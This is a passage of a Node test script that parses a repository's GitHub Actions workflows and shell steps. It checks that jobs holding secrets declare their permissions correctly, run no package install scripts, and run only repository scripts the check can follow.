// Run with: node --test scripts/test-workflows.mjs
// Reads the workflows in .github/workflows and holds them to what the jobs that hold secrets rely on (#1092). Runs
// nothing and asks GitHub nothing. WORKFLOWS_ROOT names another checkout's top folder, to try the checks on an older one.
//
// Read as text, not with a YAML parser: none is among what this test can reach (CI's Scripts job installs nothing),
// and no dependency is added for it (#1118). So the reader follows the shape these files are written in, and refuses a
// workflow it cannot follow, naming the line, rather than read less of it than GitHub would.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { join, posix } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';

const root = process.env.WORKFLOWS_ROOT || fileURLToPath(new URL('..', import.meta.url));
const folder = join(root, '.github', 'workflows');
const workflows = readdirSync(folder).filter(name => /\.ya?ml$/.test(name)).sort();
const read = name => readFileSync(join(folder, name), 'utf8');
/** A file of the checkout by its path from the top, or null when there is none. */
const readOr = path => {
	try {
		return readFileSync(join(root, path), 'utf8');
	} catch {
		return null;
	}
};

// A step's `uses:`, as the first key of a step or a later one; never a comment that happens to hold the word.
const USES = /^\s*(?:-\s+)?uses:\s*(\S+)(.*)$/;

/** The keys GitHub takes on a job. */
const JOB_KEYS = new Set([
	'name', 'permissions', 'needs', 'if', 'runs-on', 'snapshot', 'environment', 'concurrency', 'outputs', 'env', 'defaults',
	'steps', 'timeout-minutes', 'strategy', 'continue-on-error', 'container', 'services', 'uses', 'with', 'secrets',
]);

/** The lines YAML reads as structure: those of a block scalar (`run: |`, `>`) are left out, being a script's text. */
function structuralLines(text) {
	const out = [];
	let block = null;
	text.split('\n').forEach((line, i) => {
		const indent = /^ */.exec(line)[0].length;
		if (block !== null) {
			if (line.trim() === '' || indent > block) return;
			block = null;
		}
		out.push({ line, number: i + 1 });
		if (/:\s*[|>][-+0-9]*\s*(#.*)?$/.test(line)) block = indent;
	});
	return out;
}

/** A YAML anchor (`&name`) or alias (`*name`) where YAML would read one: at the start of a value or an item, or after
 * `[`, `{` or `,`. An alias copies what its anchor holds, a secret or a permission included, into another job without
 * its text naming it there. */
const ANCHOR = /(?:^\s*|[:\-[{,]\s*)[&*][A-Za-z0-9_-]+/;
const anchors = text =>
	structuralLines(text)
		.filter(({ line }) => !/^\s*#/.test(line))
		.filter(({ line }) => ANCHOR.test(line.replace(/\s#.*$/, '').replace(/(["'])(?:(?!\1).)*\1/g, '""')))
		.map(({ line, number }) => `${number}: ${line.trim()}`);

/** A workflow's jobs, by name, each with the lines of its body and the line number of the first. A job's body runs from
 * the line after its key to the next job's key or the end of `jobs:`, whatever the indentation of the comments and
 * blank lines between (#1118). Also every way the text strays from the shape this reader follows, each naming its line:
 * there, the reader could read less of a job than GitHub does, so it refuses the workflow instead. */
function readJobs(text) {
	const lines = text.split('\n');
	const faults = [];
	const fault = (number, why) => faults.push(`line ${number}: ${why}: ${lines[number - 1].trim()}`);
	const structural = structuralLines(text).filter(({ line }) => line.trim() !== '');
	for (const { line, number } of structural) {
		if (/^\s*/.exec(line)[0].includes('\t')) fault(number, 'indented with a tab, which YAML does not take and this reader cannot measure');
	}
	for (const anchor of anchors(text)) faults.push(`line ${anchor}: a YAML anchor or alias`);
	// The top level: plain keys, each once. Not a second document, a directive, a quoted or explicit key.
	const top = structural.filter(({ line }) => /^\S/.test(line) && !line.startsWith('#'));
	const keys = new Set();
	for (const { line, number } of top) {
		const key = /^([\w-]+):(?:\s|$)/.exec(line)?.[1];
		if (!key) fault(number, 'a line at the top level this reader does not follow (a second document, a directive, a quoted or explicit key)');
		else if (keys.has(key)) fault(number, `${key} given twice`);
		else keys.add(key);
	}
	const found = new Map();
	const start = top.find(({ line }) => /^jobs:/.test(line));
	if (!start) return { faults: [...faults, 'no jobs: at the top level'], found };
	if (!/^jobs:\s*(#.*)?$/.test(start.line)) fault(start.number, 'jobs written on one line');
	const end = top.find(({ number }) => number > start.number)?.number ?? lines.length + 1;
	let current = null;
	let key = null;
	let firstStep = false;
	for (const { line, number } of structural) {
		if (number <= start.number || number >= end || /^\s*#/.test(line)) continue;
		const indent = /^ */.exec(line)[0].length;
		if (indent === 2) {
			const name = /^ {2}([\w-]+):\s*(#.*)?$/.exec(line)?.[1];
			key = null;
			if (!name) {
				fault(number, 'a job written in a form this reader does not follow (on one line, quoted, explicit)');
				current = null;
				continue;
			}
			if (found.has(name)) fault(number, `the job ${name} given twice`);
			found.set(name, (current = { first: number + 1, keys: new Set() }));
			continue;
		}
		const step = key === 'steps' && (indent < 6 || (indent === 6 && !/^ {6}- /.test(line)) || (firstStep && !/^ {6}- /.test(line)));
		firstStep = false;
		if (!current) fault(number, 'a line of jobs that belongs to no job this reader can name');
		else if (indent < 4) fault(number, "indented less than a job's keys");
		else if (indent === 4) {
			key = /^ {4}([a-z][\w-]*):(?:\s|$)/.exec(line)?.[1] ?? null;
			if (!key) fault(number, "a job's key written in a form this reader does not follow (quoted, explicit, a list item)");
			else if (!JOB_KEYS.has(key)) fault(number, `${key}, which is no key of a job`);
			else if (current.keys.has(key)) fault(number, `${key} given twice in one job`);
			else current.keys.add(key);
			firstStep = key === 'steps';
		} else if (!key) fault(number, "deeper than a job's keys, which are four spaces in, with no key of the job above it");
		else if (step) fault(number, 'a step that is not a list item six spaces in');
	}
	// Each job's lines: everything up to the next job's key, comments and blank lines at any indentation included.
	const starts = [...found.values()].map(job => job.first - 1).concat(end).sort((a, b) => a - b);
	for (const job of found.values()) {
		const next = starts.find(line => line > job.first - 1);
		job.body = lines.slice(job.first - 1, next - 1);
	}
	return { faults, found };
}

/** The jobs of a workflow: each job's own text, `needs`, `permissions` (an object of scope to access, or null when the
 * job has none of its own) and `environment`. Throws, naming each line, for a workflow the reader cannot follow. */
function jobs(text) {
	const { faults, found } = readJobs(text);
	if (faults.length) throw new Error(`the reader cannot follow this workflow, so it refuses it:\n  ${faults.join('\n  ')}`);
	return new Map([...found].map(([name, { body, first }]) => [name, job(body, first)]));
}

function job(body, first) {
	const text = body.join('\n');
	const permissions = readPermissions(body);
	// The job's own lines only, comments left out, so that a comment naming a secret or a command does not count.
	// Trailing comments stay: ` # ` inside a quoted shell argument is no comment.
	const code = body.filter(line => !/^\s*#/.test(line)).join('\n');
	return { text, code, body, first, needs: readNeeds(body), permissions, environment: readEnvironment(body), secrets: namesSecrets(text) };
}

const value = line => line.replace(/(^|\s)#.*$/, '').trim();

/** A job's `needs`: one name, a flow list or a block list. */
function readNeeds(body) {
	const at = body.findIndex(line => /^ {4}needs:/.test(line));
	if (at < 0) return [];
	const inline = value(body[at].replace(/^ {4}needs:/, ''));
	if (inline) return inline.replace(/[[\]"']/g, '').split(',').map(s => s.trim()).filter(Boolean);
	const list = [];
	for (const line of body.slice(at + 1)) {
		if (/^\s*(#.*)?$/.test(line)) continue;
		const item = /^ {6}-\s+(["']?)([\w-]+)\1\s*(#.*)?$/.exec(line);
		if (!item) break;
		list.push(item[2]);
	}
	return list;
}

/** A job's `environment`: its name, given as a value or as `name:` under it, or null when the job has none. Any other
 * form comes back as a name no check expects, so that it counts as an environment and can never pass as none. */
function readEnvironment(body) {
	const at = body.findIndex(line => /^ {4}environment:/.test(line));
	if (at < 0) return null;
	const inline = value(body[at].replace(/^ {4}environment:/, ''));
	const plain = /^(["']?)([\w-]+)\1$/.exec(inline)?.[2];
	if (plain) return plain;
	const named = inline ? /^\{\s*name:\s*(["']?)([\w-]+)\1\s*\}$/.exec(inline) : /^ {6}name:\s*(["']?)([\w-]+)\1\s*(#.*)?$/.exec(body[at + 1] ?? '');
	return named?.[2] ?? `unreadable: ${body[at].trim()}`;
}

/** A job's `permissions:`, as an object of scope to access, or null when the job has none of its own. Read in every
 * form GitHub takes: a block (at any depth, with comments and blank lines in it), flow style `{ contents: write }`,
 * `read-all` or `write-all` (as `{ '*': 'read' }` or `{ '*': 'write' }`), quoted keys and values. Anything else it
 * finds there counts as `write`, under a key that says what could not be read, so that a form this reader does not
 * know can never pass as less than it is: among them an explicit key (`? permissions`), the key given twice, and a
 * line indented with a tab, each of which GitHub refuses (#1118). */
function readPermissions(body) {
	const key = /^ {4}(["']?)permissions\1\s*:/;
	const ats = body.flatMap((line, i) => (key.test(line) ? [i] : []));
	const permissions = {};
	if (body.some(line => /^ {4}\?(\s|$)/.test(line))) permissions['unreadable: an explicit key (?)'] = 'write';
	const structure = structuralLines(body.join('\n')).map(({ line }) => line);
	if (structure.some(line => /^\s*/.exec(line)[0].includes('\t') && line.trim())) permissions['unreadable: a line indented with a tab'] = 'write';
	if (ats.length > 1) permissions['unreadable: permissions given twice'] = 'write';
	if (ats.length === 0) return Object.keys(permissions).length ? permissions : null;
	const at = ats[0];
	const pair = /^(["']?)([\w-]+)\1\s*:\s*(["']?)([\w-]+)\3$/;
	const add = text => {
		const entry = pair.exec(text.trim());
		if (entry) permissions[entry[2]] = entry[4];
		else permissions[`unreadable: ${text.trim()}`] = 'write';
	};
	const inline = body[at].replace(key, '').replace(/(^|\s)#.*$/, '').trim();
	if (inline) {
		const flow = /^\{(.*)\}$/.exec(inline);
		const all = /^(["']?)(read|write)-all\1$/.exec(inline);
		if (flow) flow[1].split(',').filter(part => part.trim()).forEach(add);
		else if (all) permissions['*'] = all[2];
		else permissions[`unreadable: ${inline}`] = 'write';
		return permissions;
	}
	// A comment or a blank line inside the block does not end it; a line indented no deeper than the key does.
	for (const line of body.slice(at + 1)) {
		if (/^\s*(#.*)?$/.test(line)) continue;
		if (/^\s*/.exec(line)[0].includes('\t')) {
			permissions[`unreadable: ${line.trim()}`] = 'write';
			continue;
		}
		if (!/^ {5,}\S/.test(line)) break;
		add(line.replace(/\s#.*$/, ''));
	}
	return permissions;
}

/** Whether `text` gives a job any secret: `secrets` anywhere inside an expression (secrets.X, secrets['X'],
 * toJSON(secrets), over several lines too), or a reusable workflow's `secrets: inherit`. Read on the text as written,
 * comments included: GitHub expands an expression on any line of a `run:` block, a shell comment's too, and a YAML
 * comment that holds one only makes this answer yes, never no. */
function namesSecrets(text) {
	return /\$\{\{(?:(?!\}\})[\s\S])*?\bsecrets\b/.test(text) || /^\s*secrets:\s*inherit\b/m.test(text);
}

/** Every job `name` waits for, directly or through others. */
function before(all, name, seen = new Set()) {
	for (const need of all.get(name)?.needs ?? []) {
		if (!seen.has(need)) {
			seen.add(need);
			before(all, need, seen);
		}
	}
	return seen;
}

/** A job's steps, each as its own text. */
const steps = j => j.text.split(/\n(?= {6}- )/).slice(1);

// Every program that installs packages, builds them or runs one from the registry, by name or by path, up to the end of
// its command. An allow-list, not a list of what runs scripts: where the keys are, the one command allowed is `npm ci`
// with --ignore-scripts (build.sh's), so npm exec, npm it, install-test, rebuild, update, a package's own scripts, npx,
// yarn, pnpm, bun, node-gyp and corepack are all refused, and so is anything npm adds later. Not seen: npm reached
// some other way, such as `node …/npm-cli.js` or a variable holding its path.
const PACKAGE_TOOLS = /(?<![\w.-])(?:npm|npx|yarn|pnpm|pnpx|bun|bunx|node-gyp|corepack)(?![\w.-])[^\n;&|)]*/g;
const withScripts = code =>
	(code.match(PACKAGE_TOOLS) ?? []).filter(command => !/^npm\s+ci\b(?=[^\n]*\s--ignore-scripts(?:=true)?(?![=\w-]))/.test(command));

/** A script's text without its whole-line comments (`#`, `//`, ` * `), which run nothing. */
const codeOf = text => text.split('\n').filter(line => !/^\s*(#|\/\/|\/?\*)/.test(line)).join('\n');

// ---------------------------------------------------------------------------------------------------------------------
// Reading shell code, closely enough to find every script of the repository it runs (#1118).

const SHELL_OPERATORS = ['&>>', '<<<', '<<-', ';;&', '&&', '||', ';;', ';&', '|&', '&>', '>>', '<<', '<>', '>&', '<&', '>|', ';', '&', '|', '(', ')', '<', '>'];
const REDIRECTS = new Set(['&>>', '<<<', '<<-', '&>', '>>', '<<', '<>', '>&', '<&', '>|', '<', '>']);

/** Shell code as bash and zsh read it, for this check: its words and operators, in units, one for the code itself and
 * one for each command substitution (`$(…)`, backticks), process substitution and unquoted here-document's
 * substitutions, since the shell runs those too. Quotes, escapes, comments, `${…}`, `$((…))`, `((…))`, an array's
 * elements and here-documents' text are read as such, never as commands. Throws, with the offset, for code it cannot
 * read to the end: a quote, a substitution or a here-document never closed. */
function readShell(code) {
	const units = [];
	const fail = (at, why) => {
		throw Object.assign(new Error(why), { at });
	};
	const single = i => {
		const end = code.indexOf("'", i);
		if (end < 0) fail(i - 1, 'a quote that is never closed');
		return end + 1;
	};
	const escaped = (i, close) => {
		const open = i - 1;
		while (i < code.length && code[i] !== close) i += code[i] === '\\' ? 2 : 1;
		if (i >= code.length) fail(open, `a ${close} that is never closed`);
		return i + 1;
	};
	function double(i) {
		const open = i - 1;
		while (i < code.length && code[i] !== '"') {
			if (code[i] === '\\') i += 2;
			else if (code[i] === '$' || code[i] === '`') i = dollar(i);
			else i++;
		}
		if (i >= code.length) fail(open, 'a quote that is never closed');
		return i + 1;
	}
	function arithmetic(i, depth) {
		const open = i;
		for (; i < code.length && depth > 0; i++) {
			if (code[i] === '(') depth++;
			else if (code[i] === ')') depth--;
		}
		if (depth > 0) fail(open, 'an arithmetic expression that is never closed');
		return i;
	}
	function brace(i) {
		const open = i - 2;
		let depth = 1;
		while (i < code.length) {
			const c = code[i];
			if (c === '\\') i += 2;
			else if (c === "'") i = single(i + 1);
			else if (c === '"') i = double(i + 1);
			else if (c === '$' || c === '`') i = dollar(i);
			else {
				if (c === '{') depth++;
				if (c === '}' && --depth === 0) return i + 1;
				i++;
			}
		}
		fail(open, 'a ${ that is never closed');
	}
	// At a `$` or a backtick: past the expansion it starts.
	function dollar(i) {
		if (code[i] === '`') {
			const end = escaped(i + 1, '`');
			unit(i + 1, null, end - 1);
			return end;
		}
		if (code.startsWith('$((', i)) return arithmetic(i + 3, 2);
		if (code.startsWith('$(', i)) return unit(i + 2, ')');
		if (code.startsWith('${', i)) return brace(i + 2);
		if (code.startsWith("$'", i)) return escaped(i + 2, "'");
		if (code.startsWith('$"', i)) return double(i + 2);
		if (code.startsWith('$[', i)) return escaped(i + 2, ']');
		return i + 1;
	}
	function word(i, limit) {
		const start = i;
		while (i < limit) {
			const c = code[i];
			if (/[\s;&|()<>]/.test(c)) {
				// An array's elements, after `name=(`: words, not a command.
				if (c === '(' && /^[A-Za-z_]\w*(\[[^\]]*\])?\+?=$/.test(code.slice(start, i))) {
					i = unit(i + 1, ')', limit, true);
					continue;
				}
				break;
			}
			if (c === '\\') i += 2;
			else if (c === "'") i = single(i + 1);
			else if (c === '"') i = double(i + 1);
			else if (c === '$' || c === '`') i = dollar(i);
			else i++;
		}
		return Math.min(i, limit);
	}
	function hereDocument({ redirect, delimiter, quoted, strip }, i, limit) {
		const start = i;
		while (i < limit) {
			let end = code.indexOf('\n', i);
			if (end < 0 || end > limit) end = limit;
			const line = code.slice(i, end);
			if ((strip ? line.replace(/^\t+/, '') : line) === delimiter) {
				redirect.document = { text: code.slice(start, i), quoted };
				// An unquoted here-document's substitutions are run as the shell reads it.
				for (let j = start; j < i; ) {
					if (quoted) break;
					if (code[j] === '\\') j += 2;
					else if (code[j] === '$' || code[j] === '`') j = dollar(j);
					else j++;
				}
				return Math.min(end + 1, limit);
			}
			i = end + 1;
		}
		fail(redirect.at, `a here-document that never reaches its ${delimiter}`);
	}
	function unit(start, closer, limit = code.length, data = false) {
		const tokens = [];
		units.push({ tokens, data });
		const documents = [];
		let depth = 0;
		let i = start;
		while (i < limit) {
			const c = code[i];
			if (c === ' ' || c === '\t' || c === '\r') {
				i++;
				continue;
			}
			if (c === '\\' && code[i + 1] === '\n') {
				i += 2;
				continue;
			}
			if (c === '\n') {
				tokens.push({ type: 'separator', text: '\n', at: i });
				i++;
				for (const document of documents.splice(0)) i = hereDocument(document, i, limit);
				continue;
			}
			if (c === '#') {
				while (i < limit && code[i] !== '\n') i++;
				continue;
			}
			if (c === ')' && closer === ')' && depth === 0) return i + 1;
			const at = i;
			if (code.startsWith('((', i)) {
				i = arithmetic(i + 2, 2);
				tokens.push({ type: 'arithmetic', text: code.slice(at, i), at });
				continue;
			}
			if ((c === '<' || c === '>') && code[i + 1] === '(') {
				i = unit(i + 2, ')');
				tokens.push({ type: 'word', text: code.slice(at, i), at });
				continue;
			}
			// The descriptor before a redirection, as in 2>&1.
			const descriptor = /^\d+(?=[<>])/.exec(code.slice(i, i + 12));
			if (descriptor) i += descriptor[0].length;
			const op = SHELL_OPERATORS.find(o => code.startsWith(o, i));
			if (op) {
				i += op.length;
				if (!REDIRECTS.has(op)) {
					if (op === '(') depth++;
					if (op === ')') depth--;
					tokens.push({ type: 'separator', text: op, at });
					continue;
				}
				const redirect = { type: 'redirect', text: op, at };
				tokens.push(redirect);
				if (op === '<<' || op === '<<-') {
					while (code[i] === ' ' || code[i] === '\t') i++;
					const from = i;
					i = word(i, limit);
					const raw = code.slice(from, i);
					tokens.push({ type: 'word', text: raw, at: from });
					documents.push({ redirect, delimiter: raw.replace(/["'\\]/g, ''), quoted: /["'\\]/.test(raw), strip: op === '<<-' });
				}
				continue;
			}
			i = word(i, limit);
			if (i === at) fail(at, `a character this reader does not follow: ${c}`);
			tokens.push({ type: 'word', text: code.slice(at, i), at });
		}
		if (closer) fail(start, 'a substitution that is never closed');
		if (documents.length) fail(documents[0].redirect.at, `a here-document that never reaches its ${documents[0].delimiter}`);
		return i;
	}
	unit(0, null);
	return units;
}

const PREFIX_WORDS = new Set(['if', 'then', 'else', 'elif', 'fi', 'do', 'done', 'while', 'until', '{', '}', '!', 'time', 'coproc']);

/** The simple commands of a unit's tokens: each with its words and its redirections. Keywords, tests (`[[ … ]]`), the
 * patterns of a `case`, the list of a `for` and the name of a `function` are no command. */
function commandsOf(tokens) {
	const commands = [];
	let current = null;
	let cases = 0;
	let pattern = false;
	for (let i = 0; i < tokens.length; i++) {
		const t = tokens[i];
		if (t.type === 'separator') {
			if (/^(;;&?|;&)$/.test(t.text)) pattern = cases > 0;
			current = null;
			continue;
		}
		if (t.type === 'arithmetic') continue;
		if (t.type === 'redirect') {
			if (!current) commands.push((current = { words: [], redirects: [], at: t.at }));
			const target = tokens[i + 1]?.type === 'word' ? tokens[++i] : null;
			current.redirects.push({ op: t.text, target, document: t.document });
			continue;
		}
		if (!current) {
			if (t.text === 'esac') {
				cases = Math.max(0, cases - 1);
				pattern = false;
				continue;
			}
			if (pattern) {
				while (i < tokens.length && !(tokens[i].type === 'separator' && tokens[i].text === ')')) i++;
				pattern = false;
				continue;
			}
			if (t.text === '[[') {
				while (i < tokens.length && tokens[i].text !== ']]') i++;
				continue;
			}
			if (PREFIX_WORDS.has(t.text)) continue;
			if (t.text === 'case') {
				while (i < tokens.length && tokens[i].text !== 'in') i++;
				cases++;
				pattern = true;
				continue;
			}
			if (t.text === 'for' || t.text === 'select') {
				while (i + 1 < tokens.length && tokens[i + 1].type !== 'separator') i++;
				continue;
			}
			if (t.text === 'function') {
				i++;
				continue;
			}
			commands.push((current = { words: [], redirects: [], at: t.at }));
		}
		current.words.push(t);
	}
	return commands;
}

/** A shell word as the shell would pass it, with each `$NAME` or `${NAME}` put in that the check can resolve: a
 * variable the code gives exactly one value, which resolves in turn, or `$(command -v X)` (or `which`), which is X.
 * Null for anything else the shell works out only as it runs: a parameter, a variable given elsewhere or given two
 * values, any other expansion or substitution, a glob, `~`. */
function resolveWord(text, vars, depth = 0) {
	if (depth > 8) return null;
	let out = '';
	let quoted = false;
	for (let i = 0; i < text.length; ) {
		const c = text[i];
		if (!quoted && c === "'") {
			const end = text.indexOf("'", i + 1);
			if (end < 0) return null;
			out += text.slice(i + 1, end);
			i = end + 1;
		} else if (c === '"') {
			quoted = !quoted;
			i++;
		} else if (c === '\\') {
			if (quoted && !'$`"\\\n'.includes(text[i + 1])) out += c;
			else i++;
			out += text[i] ?? '';
			i++;
		} else if (c === '$') {
			const m = /^\$(?:\{([A-Za-z_]\w*)\}|([A-Za-z_]\w*))/.exec(text.slice(i));
			const found = m && lookup(m[1] ?? m[2], vars, depth);
			if (found == null) return null;
			out += found;
			i += m[0].length;
		} else if (c === '`' || (!quoted && '()<>'.includes(c))) return null;
		else if (!quoted && ('*?'.includes(c) || (c === '[' && text.includes(']', i)) || (c === '{' && text.includes('}', i)) || (c === '~' && i === 0))) {
			return null;
		} else {
			out += c;
			i++;
		}
	}
	return quoted ? null : out;
}

function lookup(name, vars, depth) {
	const values = vars.get(name);
	if (!values || values.size !== 1) return null;
	const [given] = values;
	const which = /^"?\$\(\s*(?:command\s+-v|which)\s+([\w.+-]+)\s*\)"?$/.exec(given);
	return which ? which[1] : resolveWord(given, vars, depth + 1);
}

const SHELLS = new Set(['bash', 'sh', 'zsh', 'dash', 'ksh']);
const INTERPRETERS = new Set(['python', 'python3', 'perl', 'ruby']);
const DECLARERS = new Set(['export', 'local', 'declare', 'typeset', 'readonly']);
/** Commands that run the command after their own options: what each takes a value after, what makes it run nothing,
 * and whether it takes NAME=value first. */
const WRAPPERS = {
	env: { values: ['-u', '--unset', '-C', '--chdir', '-P'], split: ['-S', '--split-string'], assignments: true },
	nice: { values: ['-n', '--adjustment'] },
	nohup: {},
	builtin: {},
	time: { values: [] },
	exec: { values: ['-a'] },
	command: { stop: ['-v', '-V'] },
	timeout: { values: ['-s', '--signal', '-k', '--kill-after'], operands: 1 },
	xargs: { values: ['-I', '-J', '-L', '-n', '-P', '-R', '-S', '-s', '-E', '-d', '-a', '--max-args', '--max-procs', '--delimiter', '--arg-file', '--max-lines', '--eof', '--replace'] },
	sudo: { values: ['-u', '-g', '-C', '-D', '-h', '-p', '-r', '-t', '-U', '-T'], assignments: true },
	caffeinate: { values: ['-t', '-w'] },
	arch: { values: ['-e'] },
	stdbuf: { values: ['-i', '-o', '-e'] },
};
const NODE_VALUES = new Set([
	'-r', '--require', '--import', '--loader', '--experimental-loader', '-e', '--eval', '-p', '--print', '--input-type', '-C',
	'--conditions', '--env-file', '--test-reporter', '--test-reporter-destination', '--title', '--watch-path', '--disable-warning',
]);

/** Programs a key-holding job runs by a path that is no file of the checkout, and why each is not one of the
 * repository's scripts. */
const OUTSIDE_PROGRAMS = new Map([
	['app/.build/artifacts/sparkle/Sparkle/bin/sign_update', "Sparkle's sign_update, which comes with its Swift package (release.sh)"],
]);

// A module's relative imports, read anywhere in its text, strings included: one that names no file cannot be loaded, so
// Node stops before running anything of it, and following one that is only text costs nothing.
const IMPORTS = /\b(?:from|import|require)\s*\(?\s*(['"`])(\.{1,2}\/[^'"`\n$]+)\1/g;
// An import or require whose argument is not one string: what it loads cannot be read from the text.
const DYNAMIC = /\b(?:import|require)\s*\(\s*(?:(['"`])(?:(?!\1)[^\\$\n])*\1\s*[,)])?/g;
/** Dynamic imports this check cannot follow, each known and why it may stay. */
const DYNAMIC_EXCEPTIONS = [
	{ path: 'app/check-release-build.mts', text: 'import(${JSON.stringify(devices)})', why: "in the code of a child node that reads the packaged engine's own devices.ts, after the keys are gone" },
];
// What a module needs to start a program; one without any of it runs no package tool, whatever its strings say.
const STARTS_PROGRAMS = /\bchild_process\b|\bworker_threads\b|\bprocess\s*\.\s*(?:binding|_linkedBinding|dlopen|execve)\b/;

/** Every script of the repository the given shell code runs, and every one those run in turn, as paths from the top of
 * the checkout, with how each is read: `shell`, `module` (and the modules it imports), `swift` or `other`. And every
 * way of running one this check cannot follow, each naming its file, line and command: a path in a variable it cannot
 * resolve, `eval`, a shell or interpreter reading its script from standard input (a here-document, a pipe), a script
 * that is no file of the checkout. `sources` are `{ file, code, cwd, line }`; `readScript` reads a path of the checkout
 * or gives null. */
function follow(sources, readScript) {
	const state = { scripts: new Map(), entries: new Set(), imports: new Map(), faults: [] };
	for (const { file, code, cwd, line } of sources) shell(file, code, cwd, line, new Map());
	return state;

	function shell(file, code, cwd, firstLine, inherited) {
		const lineAt = at => firstLine + (code.slice(0, at).match(/\n/g)?.length ?? 0);
		let units;
		try {
			units = readShell(code);
		} catch (error) {
			state.faults.push(`${file}:${lineAt(error.at ?? 0)}: this check cannot read the shell code here: ${error.message}`);
			return;
		}
		const commands = units.filter(unit => !unit.data).flatMap(unit => commandsOf(unit.tokens));
		const vars = new Map([...inherited].map(([name, values]) => [name, new Set(values)]));
		const assign = text => {
			const m = /^([A-Za-z_]\w*)(?:\[[^\]]*\])?\+?=([\s\S]*)$/.exec(text);
			if (m) (vars.get(m[1]) ?? vars.set(m[1], new Set()).get(m[1])).add(m[2]);
			return Boolean(m);
		};
		for (const c of commands) {
			let k = 0;
			while (k < c.words.length && assign(c.words[k].text)) k++;
			c.start = k;
			if (DECLARERS.has(c.words[k]?.text)) c.words.slice(k + 1).forEach(w => assign(w.text));
		}
		for (const c of commands) run(c);

		function run(c) {
			const end = Math.max(c.at, ...[...c.words, ...c.redirects.map(r => r.target).filter(Boolean)].map(w => w.at + w.text.length));
			const where = `${file}:${lineAt(c.at)}: ${code.slice(c.at, end).replace(/\s+/g, ' ').slice(0, 120)}`;
			const fault = why => state.faults.push(`${where}: ${why}`);
			const literal = w => (w ? resolveWord(w.text, vars) : null);
			let viaXargs = false;
			const stdin = name =>
				fault(
					viaXargs ? `${name} is given its script by xargs, which this check cannot follow`
					: c.redirects.some(r => r.op.startsWith('<<')) ? `a here-document fed to ${name}, which this check cannot follow`
					: `${name} reads its script from standard input, which this check cannot follow`,
				);
			const runScript = (path, kind) => script(path, kind, cwd, fault);
			let k = c.start;
			while (k < c.words.length) {
				const name = literal(c.words[k]);
				if (name === null) return fault('a command whose name this check cannot resolve');
				if (name.includes('/') && !name.startsWith('/')) return runScript(name, 'run');
				const base = name.split('/').pop();
				const wrapper = WRAPPERS[base];
				if (wrapper) {
					let i = k + 1;
					let operands = wrapper.operands ?? 0;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '--') {
							i++;
							break;
						}
						if (wrapper.stop?.includes(a)) return;
						if (wrapper.split?.includes(a)) {
							const line = literal(c.words[i + 1]);
							return line === null ? fault(`${base} ${a} with a command this check cannot resolve`) : shell(file, line, cwd, lineAt(c.at), vars);
						}
						if (wrapper.values?.includes(a)) i++;
						else if (a.startsWith('-') && a.length > 1) continue;
						else if (wrapper.assignments && /^[A-Za-z_]\w*=/.test(a)) continue;
						else if (operands > 0) operands--;
						else break;
					}
					if (base === 'xargs') viaXargs = true;
					k = i;
					continue;
				}
				if (base === 'eval') return fault('eval, whose code this check cannot follow');
				if (base === '.' || base === 'source') return runScript(literal(c.words[k + 1]), 'shell');
				if (base === 'trap') {
					const action = literal(c.words[k + 1]);
					return action === null ? fault('trap with code this check cannot resolve') : shell(file, action, cwd, lineAt(c.at), vars);
				}
				if (SHELLS.has(base)) {
					let code = false;
					let i = k + 1;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '-') return stdin(base);
						if (a === '--') {
							i++;
							break;
						}
						if (a === '--rcfile' || a === '--init-file') runScript(literal(c.words[++i]), 'shell');
						else if (/^--/.test(a)) continue;
						else if (/^[-+][a-zA-Z]+$/.test(a)) {
							if (a[0] === '-' && a.includes('c')) code = true;
							else if (a[0] === '-' && a.includes('s')) return stdin(base);
							if (a.endsWith('o') || a === '-O' || a === '+O') i++;
						} else break;
					}
					const arg = c.words[i];
					if (!arg) return code ? fault(`${base} -c with no code`) : stdin(base);
					if (!code) return runScript(literal(arg), 'shell');
					const text = literal(arg);
					return text === null ? fault(`${base} -c with code this check cannot resolve`) : shell(file, text, cwd, lineAt(arg.at), vars);
				}
				if (base === 'node' || base === 'nodejs') {
					let code = false;
					let tests = false;
					let i = k + 1;
					for (; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) break;
						if (a === '-') return stdin(base);
						if (a === '--') {
							i++;
							break;
						}
						if (!a.startsWith('-')) break;
						const [flag, attached] = a.split(/=(.*)/s);
						const given = attached ?? (NODE_VALUES.has(flag) ? literal(c.words[++i]) : undefined);
						if (['-c', '--check'].includes(flag)) return;
						if (['-e', '--eval', '-p', '--print'].includes(flag)) {
							// The code is in the text the package-tool check reads; one in a variable is not.
							if (given === null) return fault(`node ${flag} with code this check cannot resolve`);
							code = true;
						}
						if (flag === '--test') tests = true;
						if (['-r', '--require', '--import', '--loader', '--experimental-loader'].includes(flag)) {
							if (given === null) fault(`node ${flag} with a module this check cannot resolve`);
							else if (/^\.{0,2}\//.test(given)) runScript(given, 'module');
						}
					}
					if (code) return;
					const rest = c.words.slice(i);
					if (!rest.length) return tests ? fault('node --test with no files, which runs files this check cannot list') : stdin(base);
					for (const arg of tests ? rest : rest.slice(0, 1)) runScript(literal(arg), 'module');
					return;
				}
				if (base === 'swift') {
					for (let i = k + 1; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) return fault('swift with an argument this check cannot resolve');
						if (a === '-') return stdin(base);
						if (a.startsWith('-')) continue;
						// A file to run, or a subcommand (build, package) of Swift's own.
						return a.endsWith('.swift') ? runScript(a, 'swift') : undefined;
					}
					return stdin(base);
				}
				if (INTERPRETERS.has(base)) {
					for (let i = k + 1; i < c.words.length; i++) {
						const a = literal(c.words[i]);
						if (a === null) return fault(`${base} with an argument this check cannot resolve`);
						if (a === '-') return stdin(base);
						if (['-c', '-e', '-E', '-m'].includes(a)) return literal(c.words[i + 1]) === null ? fault(`${base} ${a} with code this check cannot resolve`) : undefined;
						if (a.startsWith('-')) continue;
						return runScript(a, 'other');
					}
					return stdin(base);
				}
				// A program outside the checkout, by name or by its full path, or a function of the script.
				return;
			}
		}
	}

	function script(path, kind, cwd, fault) {
		if (path === null || path === '') return fault('runs a script whose path this check cannot resolve');
		if (path.startsWith('/')) return kind === 'run' ? undefined : fault(`runs ${path}, a script outside the checkout`);
		const full = posix.normalize(posix.join(cwd, path));
		if (full === '..' || full.startsWith('../')) return fault(`runs ${path}, outside the checkout`);
